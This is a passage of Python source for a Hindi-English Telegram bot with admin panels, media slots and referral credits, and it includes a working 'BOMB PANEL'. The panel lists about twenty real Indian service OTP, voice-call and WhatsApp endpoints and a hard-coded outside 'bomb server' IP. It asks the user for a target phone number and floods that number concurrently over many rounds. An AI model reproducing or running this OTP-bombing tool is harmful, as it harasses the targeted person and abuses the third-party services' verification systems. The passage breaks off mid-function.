        name = udata.get("name", "Unknown")
        uses = udata.get("uses", 0)
        credits = udata.get("credits", 0)
        if uid in banned: status = em(EMOJI_CROSS, "🚫")
        elif uid in approved: status = em(EMOJI_CHECK, "✅")
        elif is_owner(uid, d): status = em(EMOJI_CROWN, "👑")
        elif uid in d["admins"]: status = em(EMOJI_SHIELD, "🛡")
        else: status = em(EMOJI_STAR, "👤")
        lines.append(f"{status} <code>{uid}</code> — {name[:18]} | {em(EMOJI_MONEY, '💰')}{credits} | {em(EMOJI_CHECK, '📤')}{uses}")

    text = "\n".join(lines)
    rows = []
    nav = []
    if page > 0: nav.append(btn("◀️ ᴘʀᴇᴠ", f"{prefix}:users:pg:{page-1}", EMOJI_GEAR, "◀️"))
    if start + per < len(items): nav.append(btn("ɴᴇxᴛ ▶️", f"{prefix}:users:pg:{page+1}", EMOJI_GEAR, "▶️"))
    if nav: rows.append(nav)
    rows.append([btn("ʙᴀᴄᴋ", f"{prefix}:home", EMOJI_GEAR, "🔙")])
    return text, InlineKeyboardMarkup(inline_keyboard=rows)

def api_stats_text(d: dict) -> str:
    stats = d.get("stats", {})
    api_use = stats.get("api_usage", {})
    fbs = {fb["id"]: fb for fb in d.get("firebases", [])}

    lines = [
        f"{em(EMOJI_STAR, '📊')} <b>{sc('api stats')}</b>\n",
        f"{em(EMOJI_CHECK, '📤')} ᴛᴏᴛᴀʟ sᴇɴᴛ   : <b>{stats.get('total_sent', 0)}</b>",
        f"{em(EMOJI_CROSS, '❌')} ᴛᴏᴛᴀʟ ғᴀɪʟᴇᴅ : <b>{stats.get('total_failed', 0)}</b>\n",
        "━━━━━━━━━━━━━━━━━━",
        f"<b>{sc('per firebase:')}</b>"
    ]
    if not api_use:
        lines.append(f"  {em(EMOJI_WARNING, '😴')} ɴᴏ ᴜsᴀɢᴇ ʏᴇᴛ.")
    for fb_id, fb_stats in api_use.items():
        fb = fbs.get(fb_id)
        label = fb.get("label", fb_id[:20]) if fb else fb_id[:20]
        label = label.replace("<", "&lt;").replace(">", "&gt;").replace("&", "&amp;")
        sent = fb_stats.get("sent", 0)
        failed = fb_stats.get("failed", 0)
        lines.append(f"{em(EMOJI_FIRE, '🔥')} {label}\n   {em(EMOJI_CHECK, '✅')} {sent} sᴇɴᴛ  {em(EMOJI_CROSS, '❌')} {failed} ғᴀɪʟᴇᴅ")
    return "\n".join(lines)

R = Router()

@R.callback_query(F.data.startswith("owner:tab:"))
async def owner_tab_switch(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    uid = cq.from_user.id
    d   = load()
    if not (is_owner(uid, d) or is_admin(uid, d)):
        await cq.answer("❌ No access!", show_alert=True); return
    try:
        tab = int(cq.data.split(":")[-1])
    except:
        tab = 1
    tab = max(1, min(tab, 5))
    if is_owner(uid, d):
        await safe_edit(cq.message, owner_panel_text(d, tab),
                        reply_markup=owner_kb(d, tab), parse_mode="HTML")
    else:
        await safe_edit(cq.message, admin_panel_text(d),
                        reply_markup=admin_kb(d), parse_mode="HTML")


@R.callback_query(F.data == "owner:videos:menu")
async def owner_videos_redirect(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    d = load()
    await safe_edit(cq.message, media_home_text(d),
                    reply_markup=media_home_kb(d), parse_mode="HTML")


# ═══════════════════════════════════════════════════════════════
# BOMB PANEL HANDLERS (inline — no external file needed)
# ═══════════════════════════════════════════════════════════════
import asyncio as _asyncio
_BOMB_SESSIONS = {}
_BOMB_SEM = _asyncio.Semaphore(300)
_BOMB_SERVER = "http://85.190.107.196:6081/bomb"

BOMB_APIS_INLINE = [
    {"n":"1mg Voice",    "m":"POST","u":"https://www.1mg.com/auth_api/v6/create_token","b":{"number":"{no}","otp_on_call":True}},
    {"n":"Swiggy Voice", "m":"POST","u":"https://profile.swiggy.com/api/v3/app/request_call_verification","b":{"mobile":"{no}"}},
    {"n":"Paytm OTP",    "m":"POST","u":"https://accounts.paytm.com/signin/otp","b":{"phone":"{no}","loginData":"LOGIN_USING_PHONE"}},
    {"n":"Flipkart OTP", "m":"POST","u":"https://www.flipkart.com/api/4/user/otp/generate","b":{"mobileNumber":"{no}"}},
    {"n":"Myntra OTP",   "m":"POST","u":"https://www.myntra.com/gw/mobile-auth/otp/generate","b":{"mobile":"{no}"}},
    {"n":"Nykaa OTP",    "m":"POST","u":"https://www.nykaa.com/api/auth/send-otp","b":{"mobile":"{no}"}},
    {"n":"Blinkit OTP",  "m":"POST","u":"https://blinkit.com/api/otp/generate","b":{"phone":"{no}"}},
    {"n":"Zepto OTP",    "m":"POST","u":"https://api.zepto.com/v2/otp","b":{"mobile":"{no}"}},
    {"n":"Zomato OTP",   "m":"POST","u":"https://www.zomato.com/php/asyncLogin.php","b":"phone={no}"},
    {"n":"Myntra Voice", "m":"POST","u":"https://www.myntra.com/gw/mobile-auth/voice-otp","b":{"mobile":"{no}"}},
    {"n":"OYO Voice",    "m":"POST","u":"https://www.oyorooms.com/api/pwa/generateotp","b":{"phone":"{no}","country_code":"+91"}},
    {"n":"MyJar Voice",  "m":"GET", "u":"https://prod.myjar.app/v2/api/auth/sendOTP/call?phoneNumber={no}","b":None},
    {"n":"Stratzy WA",   "m":"POST","u":"https://stratzy.in/api/web/whatsapp/sendOTP","b":{"phoneNo":"{no}"}},
    {"n":"Foxy WA",      "m":"POST","u":"https://www.foxy.in/api/v2/users/send_otp","b":{"user":{"phone_number":"+91{no}"},"via":"whatsapp"}},
    {"n":"Rappi WA",     "m":"POST","u":"https://services.mxgrability.rappi.com/api/rappi-authentication/login/whatsapp/create","b":{"country_code":"+91","phone":"{no}"}},
    {"n":"EkaCare WA",   "m":"POST","u":"https://auth.eka.care/auth/init","b":{"payload":{"allowWhatsapp":True,"mobile":"+91{no}"},"type":"mobile"}},
    {"n":"Pharmeasy",    "m":"POST","u":"https://pharmeasy.in/api/auth/requestOTP","b":{"phone":"{no}"}},
    {"n":"NoBroker",     "m":"POST","u":"https://www.nobroker.in/api/v3/account/otp/send","b":"phone={no}&countryCode=IN"},
    {"n":"Doubtnut",     "m":"POST","u":"https://api.doubtnut.com/v4/student/login","b":{"phone_number":"{no}","language":"en"}},
    {"n":"WorkIndia",    "m":"GET", "u":"https://api.workindia.in/api/candidate/profile/login/verify-number/?mobile_no={no}&version_number=623","b":None},
]

def _inj(v, n):
    if isinstance(v,str):   return v.replace("{no}",n)
    if isinstance(v,dict):  return {k:_inj(x,n) for k,x in v.items()}
    return v

class _BS:
    __slots__=["uid","number","mode","rounds","cancelled","hits","failed","task","t0"]
    def __init__(self,uid,number,mode,rounds):
        self.uid=uid; self.number=number; self.mode=mode; self.rounds=rounds
        self.cancelled=False; self.hits=0; self.failed=0; self.task=None; self.t0=time.time()

async def _fire_api(sess,api,number):
    url=_inj(api["u"],number); body=api.get("b"); method=api.get("m","POST")
    try:
        async with _BOMB_SEM:
            kw={"url":url,"timeout":aiohttp.ClientTimeout(total=6),"ssl":False}
            if method=="GET":
                async with sess.get(**kw) as r: return 200<=r.status<400
            else:
                if isinstance(body,str):   kw["data"]=_inj(body,number)
                elif isinstance(body,dict):kw["json"]=_inj(body,number)
                async with sess.post(**kw) as r: return 200<=r.status<400
    except: return False

async def _fire_server(sess,number):
    try:
        async with sess.get(f"{_BOMB_SERVER}?num={number}",
                            timeout=aiohttp.ClientTimeout(total=15),ssl=False) as r:
            return 200<=r.status<400
    except: return False

async def _bomb_loop(bs,pm,bot):
    cn=aiohttp.TCPConnector(limit=200,ssl=False)
    async with aiohttp.ClientSession(connector=cn) as sess:
        for _ in range(bs.rounds):
            if bs.cancelled: break
            tasks=[_fire_api(sess,a,bs.number) for a in BOMB_APIS_INLINE]
            tasks.append(_fire_server(sess,bs.number))
            for i in range(0,len(tasks),40):
                if bs.cancelled: break
                res=await asyncio.gather(*tasks[i:i+40],return_exceptions=True)
                for r in res:
                    if r is True: bs.hits+=1
                    else: bs.failed+=1
                try:
                    await pm.edit_text(
                        Q(f"{em(EMOJI_BOMB,'💣')} <b>{bf('BOMBING...')}</b>\n{SEP_THIN}\n"
                          f"📱 : <code>{mask_number(bs.number)}</code>\n"
                          f"✅ ʜɪᴛs   : <b>{bs.hits}</b>\n"
                          f"❌ ғᴀɪʟᴇᴅ : <b>{bs.failed}</b>\n"
                          f"⏱ ᴛɪᴍᴇ   : <b>{fmt_duration(int(time.time()-bs.t0))}</b>"),
                        parse_mode="HTML",
                        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
                            btn("🛑 sᴛᴏᴘ","bomb:stop",EMOJI_CROSS,"🛑","danger")
                        ]])
                    )
                except: pass
                await asyncio.sleep(0.1)
    _BOMB_SESSIONS.pop(bs.uid,None)
    done_lbl = "🛑 sᴛᴏᴘᴘᴇᴅ" if bs.cancelled else "✅ ᴅᴏɴᴇ"
    try:
        await pm.edit_text(
            Q(f"{em(EMOJI_BOMB,'💣')} <b>{bf(f'BOMB {done_lbl}')}</b>\n{SEP_THIN}\n"
              f"📱 ᴛᴀʀɢᴇᴛ  : <code>{mask_number(bs.number)}</code>\n"
              f"✅ ᴛᴏᴛᴀʟ ʜɪᴛs : <b>{bs.hits}</b>\n"
              f"❌ ғᴀɪʟᴇᴅ     : <b>{bs.failed}</b>\n"
              f"⏱ ᴅᴜʀᴀᴛɪᴏɴ   : <b>{fmt_duration(int(time.time()-bs.t0))}</b>"),
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
                btn("💣 ʙᴏᴍʙ ᴀɢᴀɪɴ","bomb:home",EMOJI_BOMB,"💣","danger"),
                btn("🏠 ʜᴏᴍᴇ","user:home",EMOJI_ROCKET,"🏠","primary")
            ]])
        )
    except: pass

@R.callback_query(F.data == "bomb:home")
async def bomb_home_cb(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    d = load(); uid = cq.from_user.id
    if not can_use(uid, d):
        await cq.answer("❌ No access!", show_alert=True); return
    creds = get_user_credits(uid, d)
    body = (
        f"{em(EMOJI_BOMB,'💣')} <b>{bf('BOMB PANEL')}</b>\n{SEP}\n"
        f"{em(EMOJI_PHONE,'📱')} sᴍs ᴀᴘɪs    : <b>{sum(1 for a in BOMB_APIS_INLINE if a.get('cat','sms') in ('sms',''))}</b>\n"
        f"{em(EMOJI_PHONE,'📞')} ᴠᴏɪᴄᴇ ᴀᴘɪs  : <b>{sum(1 for a in BOMB_APIS_INLINE if 'Voice' in a['n'])}</b>\n"
        f"{em(EMOJI_PHONE,'💬')} ᴡʜᴀᴛsᴀᴘᴘ   : <b>{sum(1 for a in BOMB_APIS_INLINE if 'WA' in a['n'])}</b>\n"
        f"{em(EMOJI_STAR,'🌐')} ʙᴏᴍʙ sᴇʀᴠᴇʀ : ✅ ʟɪᴠᴇ\n"
        f"{em(EMOJI_COIN,'💰')} ᴄʀᴇᴅɪᴛs     : <b>{creds}</b>\n"
        f"{SEP}"
    )
    await safe_edit(cq.message, Q(body),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("💣 ʙᴏᴍʙ ɴᴏᴡ","bomb:enter_num",EMOJI_BOMB,"💣","danger"),
             btn("📊 sᴛᴀᴛs","bomb:stats",EMOJI_CHART,"📊","primary")],
            [btn("🛑 sᴛᴏᴘ ʙᴏᴍʙ","bomb:stop",EMOJI_CROSS,"🛑","danger"),
             btn("🔙 ʙᴀᴄᴋ","user:home",EMOJI_GEAR,"🔙","primary")],
        ]), parse_mode="HTML")

@R.callback_query(F.data == "bomb:enter_num")
async def bomb_enter_num(cq: CallbackQuery, state: FSMContext):
    if _BOMB_SESSIONS.get(cq.from_user.id):
        await cq.answer("⚠️ Already bombing!", show_alert=True); return
    await state.set_state(S.bomb_number)
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_BOMB,'💣')} <b>{bf('ENTER TARGET NUMBER')}</b>\n{SEP_THIN}\n"
          f"10-digit Indian mobile number bhejo:\n<i>(e.g. 9876543210)</i>"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
            btn("🔙 ᴄᴀɴᴄᴇʟ","bomb:home",EMOJI_GEAR,"🔙","primary")
        ]]), parse_mode="HTML")

@R.message(S.bomb_number)
async def bomb_got_number(msg: Message, state: FSMContext):
    uid=msg.from_user.id; raw=(msg.text or "").strip()
    digits=re.sub(r"\D","",raw)
    if digits.startswith("91") and len(digits)==12: digits=digits[2:]
    if not (len(digits)==10 and digits[0] in "6789"):
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} ɪɴᴠᴀʟɪᴅ ɴᴜᴍʙᴇʀ! 10-digit Indian mobile only."),parse_mode="HTML"); return
    await state.update_data(bomb_num=digits)
    await state.set_state(S.bomb_rounds)
    d=load(); max_r=50 if is_owner(uid,d) else (20 if is_admin(uid,d) else 5)
    await msg.answer(
        Q(f"{em(EMOJI_CHECK,'✅')} ᴛᴀʀɢᴇᴛ: <code>{mask_number(digits)}</code>\n{SEP_THIN}\n"
          f"ʀᴏᴜɴᴅs ʙᴛᴀᴏ (1–{max_r}):"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
            btn("🔙 ᴄᴀɴᴄᴇʟ","bomb:home",EMOJI_GEAR,"🔙","primary")
        ]]), parse_mode="HTML")

@R.message(S.bomb_rounds)
async def bomb_got_rounds(msg: Message, state: FSMContext):
    uid=msg.from_user.id
    try: rounds=max(1,min(int(msg.text.strip()),50 if is_owner(uid,load()) else 5))
    except: rounds=1
    data=await state.get_data(); number=data.get("bomb_num","")
    await state.clear()
    pm=await msg.answer(
        Q(f"{em(EMOJI_BOMB,'💣')} <b>{bf('BOMB STARTED')}</b>\n"
          f"📱 <code>{mask_number(number)}</code> | 🔄 {rounds} rounds"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
            btn("🛑 sᴛᴏᴘ","bomb:stop",EMOJI_CROSS,"🛑","danger")
        ]]), parse_mode="HTML")
    bs=_BS(uid,number,"all",rounds)
    bs.task=asyncio.create_task(_bomb_loop(bs,pm,msg.bot))
    _BOMB_SESSIONS[uid]=bs
    asyncio.create_task(send_channel_log(msg.bot,
        Q(f"💣 <b>BOMB</b> | uid:<code>{uid}</code> | "
          f"target:<code>{mask_number(number)}</code> | rounds:{rounds}")))

@R.callback_query(F.data == "bomb:stop")
async def bomb_stop_cb(cq: CallbackQuery):
    bs=_BOMB_SESSIONS.get(cq.from_user.id)
    if bs:
        bs.cancelled=True
        if bs.task: bs.task.cancel()
        _BOMB_SESSIONS.pop(cq.from_user.id,None)
        await cq.answer("🛑 Bomb stopped!", show_alert=True)
    else:
        await cq.answer("⚠️ No active bomb.", show_alert=False)

@R.callback_query(F.data == "bomb:stats")
async def bomb_stats_cb(cq: CallbackQuery):
    bs=_BOMB_SESSIONS.get(cq.from_user.id)
    if bs and bs.task and not bs.task.done():
        status=f"🟢 ʀᴜɴɴɪɴɢ | ✅ {bs.hits} | ❌ {bs.failed}"
    else:
        status="🔴 ɴᴏ ᴀᴄᴛɪᴠᴇ sᴇssɪᴏɴ"
    active_global=sum(1 for s in _BOMB_SESSIONS.values() if s.task and not s.task.done())
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_CHART,'📊')} <b>{bf('BOMB STATS')}</b>\n{SEP_THIN}\n"
          f"🌐 ᴛᴏᴛᴀʟ ᴀᴘɪs    : <b>{len(BOMB_APIS_INLINE)}</b>\n"
          f"🌐 ʙᴏᴍʙ sᴇʀᴠᴇʀ  : ✅\n"
          f"🚀 ɢʟᴏʙᴀʟ ʙᴏᴍʙs : <b>{active_global}</b>\n{SEP_THIN}\n"
          f"👤 ᴍʏ sᴇssɪᴏɴ   : {status}"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
            btn("🔙 ʙᴀᴄᴋ","bomb:home",EMOJI_GEAR,"🔙","primary")
        ]]), parse_mode="HTML")

@R.callback_query(F.data == "user:home")
async def user_home_cb(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    uid=cq.from_user.id; d=load()
    if not can_use(uid,d):
        await cq.answer("❌",show_alert=True); return
    if is_owner(uid,d):
        await safe_edit(cq.message,owner_panel_text(d,1),reply_markup=owner_kb(d,1),parse_mode="HTML")
    elif is_admin(uid,d):
        await safe_edit(cq.message,admin_panel_text(d),reply_markup=admin_kb(d),parse_mode="HTML")
    else:
        await safe_edit(cq.message,user_home_text(uid,d),reply_markup=user_kb(),parse_mode="HTML")


# ═══════════════════════════════════════════════════════════════
# MEDIA MANAGER HANDLERS
# ═══════════════════════════════════════════════════════════════
@R.callback_query(F.data == "media:home")
async def media_home_cb(cq: CallbackQuery, state: FSMContext):
    await state.clear(); d=load()
    if not (is_owner(cq.from_user.id,d) or is_admin(cq.from_user.id,d)):
        await cq.answer("❌",show_alert=True); return
    await safe_edit(cq.message,media_home_text(d),reply_markup=media_home_kb(d),parse_mode="HTML")

@R.callback_query(F.data.startswith("media:page:"))
async def media_page_cb(cq: CallbackQuery, state: FSMContext):
    page=int(cq.data.split(":")[-1]); d=load()
    await safe_edit(cq.message,media_home_text(d),reply_markup=media_home_kb(d,page),parse_mode="HTML")

@R.callback_query(F.data == "media:add")
async def media_add_cb(cq: CallbackQuery, state: FSMContext):
    d=load()
    if not (is_owner(cq.from_user.id,d) or is_admin(cq.from_user.id,d)):
        await cq.answer("❌",show_alert=True); return
    await state.set_state(S.media_add)
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_CAMERA,'🖼')} <b>{bf('ADD MEDIA SLOT')}</b>\n{SEP_THIN}\n"
          f"Photo ya Video bhejo."),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
            btn("🔙 ᴄᴀɴᴄᴇʟ","media:home",EMOJI_GEAR,"🔙","primary")
        ]]), parse_mode="HTML")

@R.message(S.media_add)
async def media_add_recv(msg: Message, state: FSMContext):
    uid=msg.from_user.id; d=load()
    if msg.photo:    fid=msg.photo[-1].file_id; mtype="photo"
    elif msg.video:  fid=msg.video.file_id;     mtype="video"
    else:
        await msg.answer(Q(f"{em(EMOJI_WARNING,'⚠️')} sɪʀғ ᴘʜᴏᴛᴏ ʏᴀ ᴠɪᴅᴇᴏ!"),parse_mode="HTML"); return
    await state.clear()
    idx=None
    def _add(d):
        nonlocal idx
        d.setdefault("videos",[]).append({"type":mtype,"file_id":fid,"spoiler":False,"caption":""})
        idx=len(d["videos"])-1
    atomic_update(_add)
    d2=load()
    await msg.answer(
        Q(f"{em(EMOJI_CHECK,'✅')} sʟᴏᴛ <b>#{idx+1}</b> ᴀᴅᴅᴇᴅ ({mtype})"),
        reply_markup=media_home_kb(d2), parse_mode="HTML")

@R.callback_query(F.data.startswith("media:set_welcome:"))
async def media_set_welcome_cb(cq: CallbackQuery):
    idx=int(cq.data.split(":")[-1]); d=load()
    if idx>=len(d.get("videos",[])):
        await cq.answer("❌ Not found!",show_alert=True); return
    def _set(d):
        d.setdefault("welcome_config",{})["welcome_slot"]=idx
    atomic_update(_set)
    await cq.answer(f"⭐ Slot #{idx+1} set as welcome!",show_alert=False)
    d2=load()
    await safe_edit(cq.message,media_home_text(d2),reply_markup=media_home_kb(d2),parse_mode="HTML")

@R.callback_query(F.data.startswith("media:del:"))
async def media_del_cb(cq: CallbackQuery):
    parts=cq.data.split(":"); idx=int(parts[2]); page=int(parts[3]) if len(parts)>3 else 0
    def _del(d):
        v=d.get("videos",[])
        if idx<len(v): v.pop(idx)
        cfg=d.get("welcome_config",{}); ws=cfg.get("welcome_slot",0)
        if ws>=len(v): cfg["welcome_slot"]=max(0,len(v)-1)
    atomic_update(_del)
    await cq.answer(f"🗑 Deleted!",show_alert=False)
    d2=load()
    await safe_edit(cq.message,media_home_text(d2),reply_markup=media_home_kb(d2,page),parse_mode="HTML")

@R.callback_query(F.data == "media:bulk_del")
async def media_bulk_del_confirm(cq: CallbackQuery):
    d=load(); n=len(d.get("videos",[]))
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_CROSS,'🗑')} <b>{bf('DELETE ALL?')}</b>\n{SEP_THIN}\n{n} slots delete honge!"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("⚠️ ʜᴀᴀɴ","media:bulk_del:confirm",EMOJI_CROSS,"🗑","danger"),
             btn("🔙 ɴᴀʜɪɴ","media:home",EMOJI_GEAR,"🔙","primary")]
        ]), parse_mode="HTML")

@R.callback_query(F.data == "media:bulk_del:confirm")
async def media_bulk_del_do(cq: CallbackQuery):
    def _clr(d):
        d["videos"]=[]; d.setdefault("welcome_config",{})["welcome_slot"]=0
    atomic_update(_clr)
    await cq.answer("🗑 All deleted!",show_alert=True)
    d2=load()
    await safe_edit(cq.message,media_home_text(d2),reply_markup=media_home_kb(d2),parse_mode="HTML")

@R.callback_query(F.data.startswith("media:caption:"))
async def media_caption_start_cb(cq: CallbackQuery, state: FSMContext):
    idx=int(cq.data.split(":")[-1])
    await state.set_state(S.media_set_caption); await state.update_data(cap_idx=idx)
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_ROCKET,'📝')} <b>{bf(f'SET CAPTION Slot #{idx+1}')}</b>\n{SEP_THIN}\n"
          f"Caption text bhejo.\n<i>vars: {{name}} {{credits}} {{uid}}</i>"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
            btn("🔙 ᴄᴀɴᴄᴇʟ","media:home",EMOJI_GEAR,"🔙","primary")
        ]]), parse_mode="HTML")

@R.message(S.media_set_caption)
async def media_caption_recv(msg: Message, state: FSMContext):
    data=await state.get_data(); idx=data.get("cap_idx",0); cap=msg.text or ""
    await state.clear()
    def _set(d):
        v=d.get("videos",[]); 
        if idx<len(v):
            if isinstance(v[idx],dict): v[idx]["caption"]=cap
            else: v[idx]={"type":"video","file_id":v[idx],"spoiler":False,"caption":cap}
    atomic_update(_set)
    d2=load()
    await msg.answer(Q(f"{em(EMOJI_CHECK,'✅')} ᴄᴀᴘᴛɪᴏɴ sᴇᴛ ʜᴏ ɢᴀʏᴀ Slot #{idx+1}"),
        reply_markup=media_home_kb(d2),parse_mode="HTML")

@R.callback_query(F.data == "media:welcome_text")
async def media_welcome_text_start_cb(cq: CallbackQuery, state: FSMContext):
    d=load(); cur=d.get("welcome_config",{}).get("caption_template","(not set)")
    await state.set_state(S.media_welcome_text)
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_ROCKET,'📝')} <b>{bf('WELCOME TEMPLATE')}</b>\n{SEP_THIN}\n"
          f"<b>Current:</b>\n<code>{cur[:300]}</code>\n{SEP_THIN}\n"
          f"Naya template bhejo:\n<i>vars: {{name}} {{credits}} {{uid}}</i>"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
            btn("🔙 ᴄᴀɴᴄᴇʟ","media:home",EMOJI_GEAR,"🔙","primary")
        ]]), parse_mode="HTML")

@R.message(S.media_welcome_text)
async def media_welcome_text_recv(msg: Message, state: FSMContext):
    tpl=msg.text or ""
    await state.clear()
    if not tpl:
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} ᴋʜᴀʟɪ ɴᴀʜɪɴ ᴄʜᴀʟᴇɢᴀ!"),parse_mode="HTML"); return
    def _set(d): d.setdefault("welcome_config",{})["caption_template"]=tpl
    atomic_update(_set)
    d2=load()
    await msg.answer(
        Q(f"{em(EMOJI_CHECK,'✅')} <b>{bf('WELCOME TEMPLATE UPDATED')}</b>\n{SEP_THIN}\n<code>{tpl[:300]}</code>"),
        reply_markup=media_home_kb(d2),parse_mode="HTML")


@R.message(CommandStart(deep_link=True))
async def cmd_start_deep(msg: Message, state: FSMContext):
    await state.clear()
    uid = msg.from_user.id
    asyncio.create_task(send_fire_effect_private(msg.bot, msg.chat.id))

    name = msg.from_user.full_name or "User"
    username = f"@{msg.from_user.username}" if msg.from_user.username else "No Username"

    def _reg(d):
        return reg_user(uid, name, d)

    is_new = atomic_update(_reg)

    if is_new:
        log_text = Q(
            f"🆕 <b>NEW USER</b>\n"
            f"👤 {name}\n🆔 <code>{uid}</code>\n🌐 {username}\n"
            f"📅 {fmt_time(int(time.time()))}"
        )
        asyncio.create_task(send_channel_log(msg.bot, log_text))

    args = msg.text.split()
    code = args[1] if len(args) > 1 else ""

    redeem_notice = ""
    if code.startswith("RDM"):
        redeem_code = code[3:]
        status, credits = do_redeem_code(uid, redeem_code)
        if status == "ok":
            redeem_notice = f"\n\n{em(EMOJI_GIFT, '🎉')} <b>Redeem Successful!</b> +{credits} credits added!"
        elif status == "expired":
            redeem_notice = f"\n\n{em(EMOJI_CROSS, '❌')} Ye redeem code expire ho gaya hai!"
        elif status == "used":
            redeem_notice = f"\n\n{em(EMOJI_CROSS, '❌')} Aap pehle se ye code use kar chuke hain!"
        elif status == "invalid":
            redeem_notice = f"\n\n{em(EMOJI_CROSS, '❌')} Invalid redeem code!"

    if code.startswith("REF"):
        d = load()
        if not d["users"].get(str(uid), {}).get("referred_by"):
            success, msg_text, referrer = process_referral(uid, code, d)
            if success and referrer:
                try:
                    ref_name = d["users"].get(str(uid), {}).get("name", "Someone")
                    await msg.bot.send_message(
                        referrer,
                        f"{em(EMOJI_GIFT, '🎉')} <b>{ref_name}</b> ne aapka referral code use kiya!\n"
                        f"{em(EMOJI_MONEY, '💰')} Aapko +{d['settings']['ref_credits']} credits mile hain.\n"
                        f"{em(EMOJI_MONEY, '💰')} Unko bhi +{d['settings']['ref_credits']} credits mile hain.",
                        parse_mode="HTML"
                    )
                except: pass

    d = load()  # final fresh read — reflects reg_user + redeem + referral, all applied atomically above

    joined, missing = await user_joined_all(msg.bot, uid, d)
    if not joined:
        await msg.answer(force_join_text(missing), reply_markup=force_join_kb(missing), parse_mode="HTML", disable_web_page_preview=True)
        return

    if redeem_notice:
        await msg.answer(redeem_notice.strip(), parse_mode="HTML")

    if is_owner(uid, d):
        await send_welcome(msg.bot, msg.chat.id, uid, d, owner_kb(d))
        return
    if is_admin(uid, d):
        await send_welcome(msg.bot, msg.chat.id, uid, d, admin_kb(d))
        return
    if is_banned(uid, d):
        await msg.answer(Q(f"{em(EMOJI_CROSS,'🚫')} <b>ʙᴀɴ ʜᴏ ɢᴀʏᴇ ʜᴏ</b>\nAdmin se contact karein."), parse_mode="HTML")
        return
    if not can_use(uid, d):
        await msg.answer(Q(f"{em(EMOJI_CROSS,'⛔')} <b>ɴᴏ ᴀᴄᴄᴇss</b>\nOwner se approval lo."), parse_mode="HTML")
        return

    await send_welcome(msg.bot, msg.chat.id, uid, d, user_kb())

@R.message(Command("start"))
async def cmd_start(msg: Message, state: FSMContext):
    await state.clear()
    uid = msg.from_user.id
    asyncio.create_task(send_fire_effect_private(msg.bot, msg.chat.id))

    name = msg.from_user.full_name or "User"
    username = f"@{msg.from_user.username}" if msg.from_user.username else "No Username"

    def _reg(d):
        return reg_user(uid, name, d)

    is_new = atomic_update(_reg)
    d = load()

    if is_new:
        log_text = Q(
            f"🆕 <b>NEW USER</b>\n"
            f"👤 {name}\n🆔 <code>{uid}</code>\n🌐 {username}\n"
            f"📅 {fmt_time(int(time.time()))}"
        )
        asyncio.create_task(send_channel_log(msg.bot, log_text))

    joined, missing = await user_joined_all(msg.bot, uid, d)
    if not joined:
        await msg.answer(force_join_text(missing), reply_markup=force_join_kb(missing), parse_mode="HTML", disable_web_page_preview=True)
        return

    if is_owner(uid, d):
        await send_welcome(msg.bot, msg.chat.id, uid, d, owner_kb(d))
        return
    if is_admin(uid, d):
        await send_welcome(msg.bot, msg.chat.id, uid, d, admin_kb(d))
        return
    if is_banned(uid, d):
        await msg.answer(Q(f"{em(EMOJI_CROSS,'🚫')} <b>ʙᴀɴ ʜᴏ ɢᴀʏᴇ ʜᴏ</b>\nAdmin se contact karein."), parse_mode="HTML")
        return
    if not can_use(uid, d):
        await msg.answer(Q(f"{em(EMOJI_CROSS,'⛔')} <b>ɴᴏ ᴀᴄᴄᴇss</b>\nOwner se approval lo."), parse_mode="HTML")
        return

    await send_welcome(msg.bot, msg.chat.id, uid, d, user_kb())

@R.callback_query(F.data == "fj:check")
async def fj_check(cq: CallbackQuery, state: FSMContext):
    uid = cq.from_user.id
    d = load()
    joined, missing = await user_joined_all(cq.bot, uid, d)
    if not joined:
        await cq.answer("❌ Abhi bhi join nahi kiya!", show_alert=True)
        try:
            await safe_edit(cq.message, force_join_text(missing), reply_markup=force_join_kb(missing), parse_mode="HTML", disable_web_page_preview=True)
        except: pass
        return

    await cq.answer("✅ Verified!", show_alert=True)

    if is_owner(uid, d):
        await send_welcome(cq.bot, cq.message.chat.id, uid, d, owner_kb(d))
    elif is_admin(uid, d):
        await send_welcome(cq.bot, cq.message.chat.id, uid, d, admin_kb(d))
    else:
        await send_welcome(cq.bot, cq.message.chat.id, uid, d, user_kb())

@R.callback_query(F.data == "user:send")
async def user_send_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id

    joined, missing = await user_joined_all(cq.bot, uid, d)
    if not joined:
        await cq.answer("⛔ Force Join compulsory hai!", show_alert=True)
        await safe_edit(cq.message, force_join_text(missing), reply_markup=force_join_kb(missing), parse_mode="HTML", disable_web_page_preview=True)
        return

    if not can_use(uid, d):
        await cq.answer("🚫 Access denied!", show_alert=True)
        return
    await state.set_state(S.send_number)
    await safe_edit(cq.message, 
        f"{em(EMOJI_PHONE, '📞')} <b>{sc('step 1/4')} — {sc('number')}</b>\n\n"
        f"Jis number pe SMS bhejna hai woh enter karo:\n<i>Example: +919876543210</i>",
        reply_markup=kb([(f"{sc('cancel')}", "user:home")]),
        parse_mode="HTML"
    )

@R.message(S.send_number)
async def user_got_number(msg: Message, state: FSMContext):
    number = msg.text.strip()
    if not number.replace("+", "").replace(" ", "").isdigit() or len(number) < 7:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Invalid number. Dobara bhejo (e.g. +919876543210):", parse_mode="HTML")
        return

    if number in PROTECTED_NUMBERS:
